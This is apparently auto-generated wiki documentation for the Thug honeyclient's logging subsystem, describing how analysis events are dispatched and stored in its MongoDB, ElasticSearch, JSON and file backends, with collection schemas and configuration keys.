### Log Flow for a Fetched URL

```mermaid
sequenceDiagram
    participant DFT as "DFT / HTTPSession"
    participant TL as "ThugLogging"
    participant BM as "Backend modules"

    DFT->>TL: "set_url(url)"
    TL->>BM: "set_url(url) [all modules]"
    DFT->>TL: "log_connection(src, dst, method)"
    TL->>BM: "log_connection(...) [all modules]"
    DFT->>TL: "log_location(url, data)"
    TL->>BM: "log_location(...) [all modules]"
    DFT->>TL: "log_file(data, url)"
    TL->>TL: "build_sample(data)"
    TL->>BM: "log_file(sample, url) [all modules]"
    DFT->>TL: "log_event()"
    TL->>BM: "export(baseDir) [all modules]"
    TL->>BM: "log_event(baseDir) [all modules]"
```

Sources: [thug/Logging/ThugLogging.py:149-241]()

---

## Features Tracking

`Features` (owned by `ThugLogging` as `self.Features`) tracks DOM API usage counts for the current URL. It is optionally enabled via `ThugOpts.features_logging` and exported into the JSON report under `data["features"]`.

**Counter categories (partial list):**

| Counter | Tracks |
|---|---|
| `eval_count` | `eval()` invocations |
| `activex_count` | ActiveX object creations |
| `iframe_count` | `<iframe>` elements processed |
| `document_write_count` | `document.write()` calls |
| `settimeout_count` / `setinterval_count` | Timer registrations |
| `external_javascript_count` | External `<script src>` loads |
| `data_uri_count` | Data URI occurrences |

Counters are incremented via dynamically generated methods: `log.ThugLogging.Features.increase_eval_count()` or `log.ThugLogging.Features.add_characters_count(n)`. The `__getattr__` method in `Features` constructs the appropriate lambda at access time.

At the end of each analysis, `ThugLogging.clear()` calls `Features.clear()` to reset the counter dict.

Sources: [thug/Logging/Features.py:24-134]()

---

## ExploitGraph

`ExploitGraph` (used by `MongoDB`) maintains a directed graph of connections observed during the analysis. Each call to `MongoDB.log_connection` appends an edge via `self.graph.add_connection(source, destination, method)`. At `log_event` time, the graph is serialized and stored in the `graphs` collection.

The `Mapper` class in `thug/Logging/modules/Mapper.py` serves an equivalent purpose for the JSON/file logging path: it builds a `pygraphviz.AGraph` from the accumulated `locations` and `connections` data and writes an SVG file (`graph.svg`) alongside the JSON report.

Sources: [thug/Logging/modules/MongoDB.py:130-134](), [thug/Logging/modules/MongoDB.py:210-227](), [thug/Logging/modules/MongoDB.py:429-441](), [thug/Logging/modules/Mapper.py:75-368]()

---

## File System Layout

When `--file-logging` (`ThugOpts.file_logging`) is enabled, `BaseLogging.set_basedir` creates a directory tree rooted at:

```
<THUG_LOGBASE>/thug-logs/<md5(url)>/<YYYYMMDDHHmmSS>/
```

Content written by `store_content` uses MIME-type-derived subdirectories (e.g. `analysis/json/analysis.json`, `analysis/screenshots/<sha256>.pdf`). A `thug.csv` index file at `thug-logs/thug.csv` maps MD5 hashes back to original URLs.

```
thug-logs/
  thug.csv
  <md5_of_url>/
    <timestamp>/
      analysis/
        json/
          analysis.json
          graph.svg
        screenshots/
          <sha256>.pdf
```

Sources: [thug/Logging/BaseLogging.py:40-94](), [thug/Logging/ThugLogging.py:454-492](), [thug/Logging/modules/JSON.py:409-431]()

---

## Configuration

Logging backends are configured in `thug.conf`. The relevant sections are:

```ini
[mongodb]
enable:     false
host:       localhost

[elasticsearch]
enable:     false
url:        http://192.168.56.101:9200
index:      thug

[json]
enable:     false
```

The `BaseLogging.check_module` method combines the `thug.conf` `enable` flag with the corresponding `ThugOpts` attribute (e.g. `ThugOpts.json_logging`). Both must be truthy for a module to load. The MongoDB host can also be overridden at runtime with `--mongodb-address` / `ThugOpts.mongodb_address`, bypassing the config file entirely.

For full configuration reference, see [Configuration](#2.2). For CLI flags that affect logging (e.g. `-F`, `-Z`, `-G`, `-D`, `-Y`, `-U`), see [Command-Line Usage](#2.3).

Sources: [thug/Logging/BaseLogging.py:34-38](), [thug/Logging/modules/MongoDB.py:46-69](), [thug/Logging/modules/ElasticSearch.py:51-68]()

---

# Page: MongoDB Logging

# MongoDB Logging

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/Logging/BaseLogging.py](thug/Logging/BaseLogging.py)
- [thug/Logging/Features.py](thug/Logging/Features.py)
- [thug/Logging/SampleLogging.py](thug/Logging/SampleLogging.py)
- [thug/Logging/ThugLogging.py](thug/Logging/ThugLogging.py)
- [thug/Logging/modules/ElasticSearch.py](thug/Logging/modules/ElasticSearch.py)
- [thug/Logging/modules/JSON.py](thug/Logging/modules/JSON.py)
- [thug/Logging/modules/Mapper.py](thug/Logging/modules/Mapper.py)
- [thug/Logging/modules/MongoDB.py](thug/Logging/modules/MongoDB.py)

</details>



## Purpose and Scope

This page documents the MongoDB logging backend for Thug, implemented in `thug/Logging/modules/MongoDB.py`. It covers the `MongoDB` class in detail: initialization and configuration, all collection schemas, GridFS usage for binary data, the `chain_id` counter for connection ordering, and ExploitGraph storage.

For an overview of the logging subsystem as a whole — including how `ThugLogging` dispatches to this and other backends — see page [7](). For JSON logging, see [7.3](). For ElasticSearch logging, see [7.2]().

---

## Architecture Overview

The `MongoDB` class is one of several pluggable logging modules loaded by `ThugLogging` via `LoggingModules`. When enabled, it receives the same structured events as other backends (JSON, ElasticSearch) and persists them into a dedicated MongoDB database.

**Diagram: MongoDB module in the logging dispatch chain**

```mermaid
graph TD
    TL["ThugLogging\n(thug/Logging/ThugLogging.py)"]
    RM["resolve_method(name)"]
    MDB["MongoDB\n(thug/Logging/modules/MongoDB.py)"]
    DB["MongoDB database: thug"]
    DBFS["MongoDB database: thugfs\n(GridFS)"]
    ES["ElasticSearch module"]
    JSON["JSON module"]

    TL --> RM
    RM --> MDB
    RM --> ES
    RM --> JSON
    MDB --> DB
    MDB --> DBFS
```

Sources: [thug/Logging/ThugLogging.py:120-144](), [thug/Logging/modules/MongoDB.py:36-106]()

---

## Configuration and Initialization

The `MongoDB` class reads its configuration from two places, in priority order:

1. **Runtime override**: `log.ThugOpts.mongodb_address` (set via the `--mongodb-address` CLI flag). If set, it is used directly as the connection host string.
2. **Config file**: The `[mongodb]` section of `thug.conf`.

**`thug.conf` MongoDB section:**

```ini
[mongodb]
enable:     true
host:       localhost
port:       27017
```

The `__init_config` method in `MongoDB` handles both sources. If neither results in a valid configuration, `self.enabled` is set to `False` and all logging methods become no-ops.

[thug/Logging/modules/MongoDB.py:46-69]()

### Database and Collection Setup

`__init_db` creates a `pymongo.MongoClient` connection and assigns collections from the `thug` database. Binary content is stored in a separate GridFS instance on the `thugfs` database.

```
Connection target:   opts["host"]
Primary database:    connection.thug
GridFS database:     connection.thugfs
```

A unique index is created on the `urls` collection at startup:

```python
self.urls.create_index("url", unique=True)
```

[thug/Logging/modules/MongoDB.py:71-109]()

### `enabled` Flag

Every public method in `MongoDB` checks `if not self.enabled: return` as its first statement. This means a misconfigured or unavailable MongoDB instance causes all calls to silently no-op rather than raise exceptions.

---

## URL Deduplication: The `urls` Collection

The `urls` collection acts as a URL registry shared across all analyses. A given URL string maps to exactly one MongoDB `ObjectId`, regardless of how many times or in how many analyses it appears.

The `get_url(url)` method handles this:

1. Attempts `insert_one({"url": url})`.
2. On `DuplicateKeyError` (because of the unique index), falls back to `find_one` via `__get_url`.
3. Returns the `ObjectId` (`_id`) for use as a foreign key in other collections.

This allows cross-analysis queries such as "which analyses visited this URL?"

[thug/Logging/modules/MongoDB.py:118-128]()

---

## Analysis Lifecycle: `set_url`

`set_url(url)` is the entry point for a new analysis session. It:

1. Creates a new `ExploitGraph(url)` instance stored at `self.graph`.
2. Resolves or creates a URL entry via `get_url(url)`, stored at `self.url_id`.
3. Inserts a document into the `analyses` collection containing full analysis metadata.
4. Stores the resulting `ObjectId` at `self.analysis_id`, which is used as a foreign key in every subsequent collection insert.
5. Resets the `chain_id` counter to 0 via `self.chain_id = self.make_counter(0)`.

[thug/Logging/modules/MongoDB.py:130-172]()

---

## Collection Schemas

All collections (except `urls`) include `analysis_id` as a foreign key linking back to the `analyses` collection entry for the current run.

### analyses

Stores per-analysis metadata created by `set_url`.

| Field | Description |
|---|---|
| `url_id` | ObjectId referencing `urls` collection |
| `timestamp` | Datetime string of analysis start |
| `thug.version` | Thug version string |
| `thug.jsengine.engine` | JS engine name |
| `thug.jsengine.version` | JS engine version |
| `thug.personality.useragent` | Selected user agent key |
| `thug.plugins.acropdf` | Acrobat Reader version or `"disabled"` |
| `thug.plugins.javaplugin` | Java Plugin version or `"disabled"` |
| `thug.plugins.shockwaveflash` | Shockwave Flash version or `"disabled"` |
| `thug.options.local` | Boolean: local analysis mode |
| `thug.options.nofetch` | Boolean: no-fetch mode |
| `thug.options.proxy` | Proxy string or `None` |
| `thug.options.events` | List of additional DOM events |
| `thug.options.delay` | Max setTimeout/setInterval delay (ms) |
| `thug.options.referer` | Referer string |
| `thug.options.timeout` | Analysis timeout (seconds) |
| `thug.options.threshold` | Max pages to fetch |
| `thug.options.extensive` | Boolean: extensive fetch mode |

Plugin versions are retrieved via `get_vuln_module`, which checks `ThugVulnModules` for the `_disabled` flag and returns `"disabled"` if the module is not active.

[thug/Logging/modules/MongoDB.py:130-172](), [thug/Logging/modules/MongoDB.py:174-180]()

---

### urls

| Field | Description |
|---|---|
| `url` | URL string (unique index) |

Created/looked up via `get_url`. Shared across all analyses.

---

### connections

Populated by `log_connection`. Records each page-to-page transition (HTTP redirect, iframe load, href navigation, etc.).

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `chain_id` | Monotonically increasing integer (see below) |
| `source_id` | ObjectId referencing `urls` |
| `destination_id` | ObjectId referencing `urls` |
| `method` | How the transition occurred (e.g. `"http-redirect"`, `"iframe"`, `"href"`) |
| `flags` | Dict of additional flags (e.g. `{"exploit": True}`) |

`log_connection` also calls `self.graph.add_connection(source, destination, method)` to update the in-memory `ExploitGraph`.

[thug/Logging/modules/MongoDB.py:210-227]()

#### The `chain_id` Counter

`chain_id` is a Python generator created by `make_counter(0)`:

```python
@staticmethod
def make_counter(p):
    _id = p
    while True:
        yield _id
        _id += 1
```

Each call to `log_connection` advances it by one via `next(self.chain_id)`. The counter is reset to 0 at the start of each analysis in `set_url`. Its purpose is to allow consumers to reconstruct the exact ordering of the redirection chain when querying the `connections` collection.

[thug/Logging/modules/MongoDB.py:111-116]()

---

### locations

Populated by `log_location`. Records the content retrieved from each URL visited. The raw content is stored in GridFS; this document holds only the metadata and a reference.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url_id` | ObjectId referencing `urls` |
| `status` | HTTP status code |
| `content_id` | GridFS ObjectId in `thugfs` (or `None`) |
| `content-type` | Server-reported content type |
| `md5` | MD5 hex digest of content |
| `sha256` | SHA-256 hex digest |
| `ssdeep` | ssdeep fuzzy hash |
| `flags` | Dict of additional flags (e.g. `{"error": True}`) |
| `size` | Content size in bytes |
| `mime-type` | Evaluated MIME type |

The content binary is put into GridFS:

```python
content_id = self.fs.put(content, mtype=data.get("mtype", None))
```

[thug/Logging/modules/MongoDB.py:182-208]()

---

### samples

Populated by `log_file`. Stores metadata about recognized malicious file types (PE, ELF, PDF, JAR, SWF, DOC, RTF, CAB). The binary data itself goes into GridFS.

Duplicate detection is performed before insertion: if a document with the same `analysis_id`, `type`, `md5`, and `sha1` already exists, the insert is skipped.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url_id` | ObjectId referencing `urls` |
| `sample_id` | GridFS ObjectId in `thugfs` |
| `type` | Sample type string (e.g. `"PE"`, `"JAR"`) |
| `md5` | MD5 hex digest |
| `sha1` | SHA-1 hex digest |
| `sha256` | SHA-256 hex digest |
| `ssdeep` | ssdeep fuzzy hash |
| `imphash` | PE import hash (PE samples only) |

[thug/Logging/modules/MongoDB.py:374-404]()

---

### behaviors

Populated by `add_behavior_warn` → `add_behavior`. Records suspicious or malicious behaviors observed during analysis.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `description` | Human-readable behavior description |
| `cve` | CVE identifier if applicable |
| `snippet` | Associated code snippet tag |
| `method` | Analysis method (default: `"Dynamic Analysis"`) |
| `timestamp` | Datetime string |

A document is only inserted if at least one of `cve` or `description` is non-empty.

[thug/Logging/modules/MongoDB.py:501-519]()

---

### exploits

Populated by `log_exploit_event`. Records confirmed exploit detections.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url_id` | ObjectId referencing `urls` |
| `module` | Module or ActiveX control that was exploited |
| `description` | Description of the exploit |
| `cve` | CVE identifier if available |
| `data` | Additional data |

[thug/Logging/modules/MongoDB.py:229-250]()

---

### classifiers

Populated by `log_classifier`. Records YARA rule matches from any of the eight classifier types.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url_id` | ObjectId referencing `urls` |
| `classifier` | Classifier name (e.g. `"html"`, `"js"`, `"url"`, `"sample"`) |
| `rule` | YARA rule name that matched |
| `meta` | YARA rule meta dict |
| `tags` | YARA rule tags |

[thug/Logging/modules/MongoDB.py:252-274]()

---

### codes

Populated by both `add_code_snippet` and `add_shellcode_snippet`. Stores dynamic code identified during analysis.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `snippet` | Code content (string for regular code; base64 bytes for shellcode) |
| `language` | Language string (e.g. `"Javascript"`, `"Assembly"`) |
| `relationship` | Relationship to referencing page (e.g. `"Contained_Inside"`) |
| `tag` | UUID hex string for cross-referencing with `behaviors` |
| `method` | Analysis method |

Shellcode snippets are stored base64-encoded to handle arbitrary binary content safely.

[thug/Logging/modules/MongoDB.py:465-499]()

---

### certificates

Populated by `log_certificate`. Stores SSL/TLS certificates collected from servers.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url_id` | ObjectId referencing `urls` |
| `certificate` | Certificate string |

Only populated when `log.ThugOpts.cert_logging` is `True`.

[thug/Logging/modules/MongoDB.py:529-539]()

---

### cookies

Populated by `log_cookies`. Iterates `log.HTTPSession.cookies` and stores each cookie's attributes.

Stored attributes include: `comment`, `comment_url`, `discard`, `domain`, `domain_initial_dot`, `domain_specified`, `expires`, `name`, `path`, `path_specified`, `port`, `port_specified`, `rfc2109`, `secure`, `value`, `version`. `None`-valued attributes are omitted.

[thug/Logging/modules/MongoDB.py:333-365]()

---

### images

Populated by `log_image_ocr`. Stores results of OCR-based image analysis.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `classifier` | Always `"OCR"` |
| `url_id` | ObjectId referencing `urls` |
| `result` | OCR text result string |

[thug/Logging/modules/MongoDB.py:276-293]()

---

### screenshots

Populated by `log_screenshot`. Stores base64-encoded PDF screenshots of analyzed pages.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url` | ObjectId referencing `urls` (note: field name is `url`, value is an ObjectId) |
| `screenshot` | Base64-encoded string of the PDF screenshot |

[thug/Logging/modules/MongoDB.py:295-313]()

---

### favicons

Populated by `log_favicon`. Stores perceptual hashes of page favicons.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `url` | ObjectId referencing `urls` |
| `dhash` | Perceptual difference hash string |

[thug/Logging/modules/MongoDB.py:315-331]()

---

### honeyagent

Populated by `log_honeyagent` → `log_analysis_module`. Stores HoneyAgent Java sandbox reports.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `sample_id` | ObjectId of the corresponding `samples` document |
| `report` | HoneyAgent JSON report |

The method first looks up the sample in the `samples` collection by `md5` and `sha1` to obtain `sample_id`. If the sample is not found, nothing is inserted.

[thug/Logging/modules/MongoDB.py:549-568]()

---

### json

Populated by `log_json`, which is called from `log_event`. Stores the full JSON analysis report generated by the `JSON` logging module — but only when `log.ThugOpts.json_logging` is `True` and the `JSON` module is present in `ThugLogging.modules`.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `report` | Full JSON analysis report string |

[thug/Logging/modules/MongoDB.py:406-427]()

---

### graphs

Populated by `log_event`. Stores the serialized `ExploitGraph` after the analysis completes.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `graph` | Serialized JSON exploit graph produced by `ExploitGraph.draw()` |

[thug/Logging/modules/MongoDB.py:429-441]()

---

### awis

Populated by `log_awis`. Stores AWIS (Alexa Web Information Service) query reports.

| Field | Description |
|---|---|
| `analysis_id` | ObjectId of current analysis |
| `report` | AWIS report dict |

Only called when `log.ThugOpts.awis` is `True`.

[thug/Logging/modules/MongoDB.py:541-547]()

---

## GridFS Usage

Binary content is never stored directly in MongoDB documents. Instead, it is written to GridFS in the `thugfs` database and referenced by ObjectId.

**Diagram: GridFS storage in MongoDB**

```mermaid
graph LR
    LOGFILE["log_file(data, url, params)"]
    LOGLOC["log_location(url, data, flags)"]
    FS["gridfs.GridFS\n(thugfs database)"]
    SAMPLES["samples collection\nsample_id = ObjectId"]
    LOCATIONS["locations collection\ncontent_id = ObjectId"]

    LOGFILE -->|"fs.put(data['data'])"| FS
    LOGLOC -->|"fs.put(content, mtype=...)"| FS
    FS -->|"returns ObjectId"| SAMPLES
    FS -->|"returns ObjectId"| LOCATIONS
```

Sources: [thug/Logging/modules/MongoDB.py:71-104](), [thug/Logging/modules/MongoDB.py:182-208](), [thug/Logging/modules/MongoDB.py:374-404]()

---

## ExploitGraph Integration

The `ExploitGraph` class (imported from `thug/Logging/modules/ExploitGraph.py`) is used to build an in-memory directed graph of URL connections during the analysis session.

**Lifecycle:**

```mermaid
sequenceDiagram
    participant TL as "ThugLogging"
    participant MDB as "MongoDB"
    participant EG as "ExploitGraph"
    participant COL as "graphs collection"

    TL->>MDB: "set_url(url)"
    MDB->>EG: "ExploitGraph(url)"
    TL->>MDB: "log_connection(src, dst, method)"
    MDB->>EG: "graph.add_connection(src, dst, method)"
    TL->>MDB: "log_event(basedir)"
    MDB->>EG: "graph.draw()"
    EG-->>MDB: "serialized graph G"
    MDB->>COL: "insert_one({analysis_id, graph: G})"
```

Sources: [thug/Logging/modules/MongoDB.py:130-134](), [thug/Logging/modules/MongoDB.py:210-227](), [thug/Logging/modules/MongoDB.py:429-441]()

---

## Method-to-Collection Map

**Diagram: MongoDB methods and their target collections**

```mermaid
graph LR
    SU["set_url()"] --> ANALYSES["analyses"]
    SU --> URLS["urls"]
    GU["get_url()"] --> URLS

    LL["log_location()"] --> LOCATIONS["locations"]
    LL --> URLS
    LL --> FS["thugfs (GridFS)"]

    LC["log_connection()"] --> CONNECTIONS["connections"]
    LC --> URLS

    LEE["log_exploit_event()"] --> EXPLOITS["exploits"]
    LC2["log_classifier()"] --> CLASSIFIERS["classifiers"]
    ACS["add_code_snippet()"] --> CODES["codes"]
    ASS["add_shellcode_snippet()"] --> CODES
    ABW["add_behavior_warn()"] --> BEHAVIORS["behaviors"]
    LCERT["log_certificate()"] --> CERTIFICATES["certificates"]
    LCOOK["log_cookies()"] --> COOKIES["cookies"]
    LIOCR["log_image_ocr()"] --> IMAGES["images"]
    LSS["log_screenshot()"] --> SCREENSHOTS["screenshots"]
    LF["log_favicon()"] --> FAVICONS["favicons"]
    LHA["log_honeyagent()"] --> HONEYAGENT["honeyagent"]
    LJ["log_json()"] --> JSON["json"]
    LE["log_event()"] --> GRAPHS["graphs"]
    LA["log_awis()"] --> AWIS["awis"]

    LFF["log_file()"] --> SAMPLES["samples"]
    LFF --> FS
```

Sources: [thug/Logging/modules/MongoDB.py:130-568]()

---

## Quick Reference: All Collections

| Collection | Populated by | Binary in GridFS? |
|---|---|---|
| `analyses` | `set_url` | No |
| `urls` | `get_url` | No |
| `connections` | `log_connection` | No |
| `locations` | `log_location` | Yes (`content_id`) |
| `samples` | `log_file` | Yes (`sample_id`) |
| `behaviors` | `add_behavior_warn` | No |
| `exploits` | `log_exploit_event` | No |
| `classifiers` | `log_classifier` | No |
| `codes` | `add_code_snippet`, `add_shellcode_snippet` | No |
| `certificates` | `log_certificate` | No |
| `cookies` | `log_cookies` | No |
| `images` | `log_image_ocr` | No |
| `screenshots` | `log_screenshot` | No (base64 in document) |
| `favicons` | `log_favicon` | No |
| `honeyagent` | `log_honeyagent` | No |
| `json` | `log_json` | No |
| `graphs` | `log_event` | No |
| `awis` | `log_awis` | No |

---

## The `fix` Utility Method

`fix(data, drop_spaces=True)` is a static method used throughout the `MongoDB` class to normalize text before storage. It:

1. Returns an empty string for falsy input.
2. Decodes bytes using charset detection (via `log.Encoding.detect`), defaulting to UTF-8.
3. When `drop_spaces=True` (the default), strips newlines and surrounding whitespace from the result.

Code snippets stored via `add_code_snippet` use `drop_spaces=False` to preserve source formatting.

[thug/Logging/modules/MongoDB.py:443-463]()

---

# Page: ElasticSearch Logging

# ElasticSearch Logging

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/Logging/BaseLogging.py](thug/Logging/BaseLogging.py)
- [thug/Logging/Features.py](thug/Logging/Features.py)
- [thug/Logging/SampleLogging.py](thug/Logging/SampleLogging.py)
- [thug/Logging/ThugLogging.py](thug/Logging/ThugLogging.py)
- [thug/Logging/modules/ElasticSearch.py](thug/Logging/modules/ElasticSearch.py)
- [thug/Logging/modules/JSON.py](thug/Logging/modules/JSON.py)
- [thug/Logging/modules/Mapper.py](thug/Logging/modules/Mapper.py)
- [thug/Logging/modules/MongoDB.py](thug/Logging/modules/MongoDB.py)

</details>



This page documents the ElasticSearch logging module: how it is structured, configured, enabled, and how it accumulates and exports analysis data. For an overview of all logging backends and how `ThugLogging` dispatches to them, see [7](). For the JSON logging module (which ElasticSearch inherits from) see [7.3](). For MongoDB logging, see [7.1]().

---

## Overview

The `ElasticSearch` class ([thug/Logging/modules/ElasticSearch.py]()) is one of several optional logging backends managed by `ThugLogging`. It does not independently collect data. Instead, it **subclasses `JSON`** and reuses the full JSON data-accumulation pipeline, then adds a single `export` method that pushes the completed session document into an ElasticSearch index at the end of each analysis.

This design means:
- All event recording (behaviors, connections, exploits, classifiers, code snippets, etc.) goes through the inherited `JSON` methods.
- The ElasticSearch module stores one document per analysis session, whose structure mirrors the JSON log file described in [7.3]().

---

## Class Hierarchy and Inheritance

**Class hierarchy diagram: ElasticSearch inherits from JSON**

```mermaid
classDiagram
    class JSON {
        +provider: bool
        +data: dict
        +json_enabled: bool
        +set_url(url)
        +add_code_snippet(...)
        +add_shellcode_snippet(...)
        +log_connection(...)
        +log_location(...)
        +log_exploit_event(...)
        +log_classifier(...)
        +log_image_ocr(...)
        +log_screenshot(...)
        +log_favicon(...)
        +log_awis(...)
        +log_cookies()
        +add_behavior_warn(...)
        +log_file(...)
        +export(basedir)
        +get_json_data(basedir)
    }

    class ElasticSearch {
        +enabled: bool
        +opts: dict
        +es: elasticsearch.Elasticsearch
        -__init_config()
        -__init_elasticsearch()
        +export(basedir)
    }

    JSON <|-- ElasticSearch
```

Sources: [thug/Logging/modules/ElasticSearch.py:37-88](), [thug/Logging/modules/JSON.py:36-439]()

---

## Initialization Flow

When `ThugLogging` loads its modules, it instantiates `ElasticSearch()`. Initialization proceeds through two steps:

1. **`JSON.__init__(self, provider=True)`** — primes the data accumulation dictionary and sets `self.provider = True`. This ensures `json_enabled` returns `True` regardless of the `json_logging` ThugOpt, so all `JSON` accumulation methods store data as events arrive.

2. **`__init_elasticsearch()`** — reads `thug.conf`, connects to the ES host, creates the index if needed, and sets `self.enabled`.

**Initialization sequence diagram**

```mermaid
sequenceDiagram
    participant TL as "ThugLogging.__init_config"
    participant ES as "ElasticSearch.__init__"
    participant J as "JSON.__init__(provider=True)"
    participant CFG as "__init_config"
    participant ESClient as "elasticsearch.Elasticsearch"

    TL->>ES: "instantiate if check_module passes"
    ES->>J: "JSON.__init__(provider=True)"
    J-->>ES: "self.data dict ready, self.provider=True"
    ES->>CFG: "__init_config()"
    CFG-->>ES: "opts[url], opts[index] or False"
    ES->>ESClient: "Elasticsearch(opts['url'])"
    ESClient-->>ES: "self.es"
    ES->>ESClient: "self.es.ping()"
    alt "ping succeeds"
        ES->>ESClient: "indices.create(index=opts['index'])"
        ES-->>TL: "self.enabled = True"
    else "ping fails"
        ES-->>TL: "self.enabled = False, warning logged"
    end
```

Sources: [thug/Logging/modules/ElasticSearch.py:38-81](), [thug/Logging/modules/JSON.py:37-53](), [thug/Logging/ThugLogging.py:120-130]()

---

## Configuration

ElasticSearch logging requires both a runtime flag and a configuration file entry to be active.

### Enabling Conditions

`BaseLogging.check_module` enforces two independent gates:

| Gate | Source | Key |
|---|---|---|
| Runtime opt | `log.ThugOpts.elasticsearch_logging` | Set via CLI `-E` / `ThugAPI.set_elasticsearch_logging()` |
| Config file | `thug.conf` `[elasticsearch]` `enable` | Must be `true` |

If either is false, the module is not loaded at all. If the module is loaded but the ElasticSearch server is unreachable (ping fails), `self.enabled` is set to `False` and no data is exported.

Sources: [thug/Logging/BaseLogging.py:34-38](), [thug/Logging/modules/ElasticSearch.py:46-81]()

### `thug.conf` Keys

The `[elasticsearch]` section in `thug.conf` recognizes these keys:

| Key | Type | Description |
|---|---|---|
| `enable` | boolean | Must be `true` to activate the module |
| `url` | string | Full URL of the ElasticSearch endpoint (e.g. `http://localhost:9200`) |
| `index` | string | Name of the index to write documents into |

These are read by `__init_config` in [thug/Logging/modules/ElasticSearch.py:51-68]().

### `provider=True` Flag Behavior

When `ElasticSearch` calls `JSON.__init__(self, provider=True)`, the `json_enabled` property in `JSON` evaluates to:

```
log.ThugOpts.json_logging  OR  "json" in log.ThugLogging.formats  OR  self.provider
```

Because `self.provider` is `True`, `json_enabled` is always `True` while the ES module is active. This keeps all inherited data-accumulation methods operational even when JSON file logging is disabled.

Sources: [thug/Logging/modules/JSON.py:96-102](), [thug/Logging/modules/ElasticSearch.py:39]()

---

## Data Accumulation

`ElasticSearch` does not override any data accumulation methods. Every event recorded during analysis calls the inherited `JSON` methods, which append to the `self.data` dictionary. The complete structure of `self.data` is:

| Key | Content |
|---|---|
| `url` | Analysis root URL |
| `timestamp` | Session start time |
| `logtype` | `"json-log"` |
| `thug` | Thug version, JS engine, personality, plugin versions, options |
| `awis` | AWIS domain intelligence reports |
| `behavior` | Behavioral warnings (redirects, exploit alerts, etc.) |
| `classifiers` | YARA rule matches |
| `code` | Code snippets (JS, VBS, shellcode) |
| `connections` | Source → destination transitions with method labels |
| `cookies` | HTTP cookies observed |
| `exploits` | Exploit events with CVE, module, description |
| `favicons` | Favicon dhash entries |
| `files` | Downloaded sample metadata |
| `images` | OCR analysis results |
| `locations` | URLs fetched with MIME type, size, and hash data |
| `screenshots` | Base64-encoded PDF screenshots |

Sources: [thug/Logging/modules/JSON.py:54-94]()

---

## Export

At the end of each analysis session, `ThugLogging.log_event()` calls `export(basedir)` on every registered module via `resolve_method("export")`.

**`ElasticSearch.export`** ([thug/Logging/modules/ElasticSearch.py:83-88]()):

- Does nothing and returns `None` if `self.enabled` is `False`.
- If enabled, calls `self.es.index(index=self.opts["index"], document=self.data)`.
